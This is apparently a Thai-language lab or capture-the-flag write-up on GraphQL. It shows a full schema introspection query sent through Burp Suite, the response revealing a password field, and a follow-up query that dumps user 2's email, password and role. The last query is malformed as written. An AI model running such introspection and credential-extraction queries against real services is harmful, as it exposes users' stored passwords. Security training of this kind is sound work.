# GraphQL
→ คล้าย ๆ กับ REST API 
* `rest api` ขออย่างนึงอาจจะได้อย่างอื่นแถมมาด้วย เช่น
ถ้าจะเอาแค่ **ชื่อ, ที่อยู่** จาก `/users/1` มันจะแถมเบอร์โทร, อีเมล etc. ซึ่งเราไม่ต้องการ 
* `graphql` จะมาแก้ มันจะเอาข้อมูลที่เราขอออกมาเท่านั้น
## let's solve
* เข้าหน้า lsetting แล้วมี graphql โผล่ขึ้นมาใน burp suit!

ลองแก้ไขตามนี้เพื่อดูข้อมูลข้างใน!
```graphql
{
	"query": "{
	__schema { //ดูจากโครงสร้างทั้งหมด
		types { 
			name //บอกชื่อก้อนข้อมูล เช่น Users, Email, *Password* 
			kind //บอกประเภท ex. object, enum, scalar
			fields { //ดู column ในก้อนนั้น
				name //ชื่อ column
				type { //เข้ามาดูชนิดข้อมูลที่หุ้มไว้ 
					name //ถ้าเป็นชนิดง่ายจะโชว์ตรงนี้ ex. string
					kind //ดูว่ามีกฎอะไรหุ้มไว้อยู่มั้ย เช่น ห้ามว่าง(NON_NULL), เป็น List
					ofType { //เปิดกล่องดูเนื้อหาข้างในจริง ๆ ตรงนี้(ถ้าข้างบนเป็น NON_NULL, List)
						name //บอกชื่อจริง ๆ ที่เก็บ ex. string, int
						kind //ประเภทจริง ๆ ex. SCALAR
					}
				}
			}
		}
	}"
}
```
response:
```graphql
{
  "data": {
    "__schema": {
      "types": [
        {
          "name": "User",
          "kind": "OBJECT",
          "fields": [
            {
              "name": "id",
              "type": { "name": null, "kind": "NON_NULL", "ofType": { "name": "Int", "kind": "SCALAR" } }
            },
            {
              "name": "username",
              "type": { "name": null, "kind": "NON_NULL", "ofType": { "name": "String", "kind": "SCALAR" } }
            },
            {
              "name": "email",
              "type": { "name": null, "kind": "NON_NULL", "ofType": { "name": "String", "kind": "SCALAR" } }
            },
            {
              "name": "password", <<อ่ะจ๊ะเอ๋ 👀
              "type": { "name": null, "kind": "NON_NULL", "ofType": { "name": "String", "kind": "SCALAR" } }
            },
            {
              "name": "full_name",
              "type": { "name": "String", "kind": "SCALAR", "ofType": null }
            },
            {
              "name": "bio",
              "type": { "name": "String", "kind": "SCALAR", "ofType": null }
            },
            {
              "name": "role",
              "type": { "name": "String", "kind": "SCALAR", "ofType": null }
            }
          ]
        }
      ]
    }
  }
}
```
พอเราเห็นว่ามันมี password โผล่มาให้เราเรียกมันออกมาได้ ก็เรียกเล้ย
```graphql
{
"query": "{ u1: (userid: 2) {id username email **password** role}}
}
```
อธิบาย: เก็บข้อมูลของ userid 2 ไว้ในตัวแปรชื่อ u1 โดยเรียกข้อมูล id username email **password** role
